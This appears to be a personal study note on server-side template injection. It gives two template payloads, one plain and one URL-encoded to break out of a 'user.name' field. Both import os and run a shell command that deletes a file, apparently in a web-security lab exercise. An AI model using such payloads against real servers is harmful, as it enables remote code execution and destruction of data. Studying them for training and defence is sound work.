---
tags:
  - web
  - programming
---
A [[Templating Language]]
# RCE
```
{%import os%}{{os.system('rm /home/carlos/morale.txt')}}
```
### Escaping Input URL Encoded
```
user.name}}{%25+import+os+%25}{{os.system('rm%20/home/carlos/morale.txt')
```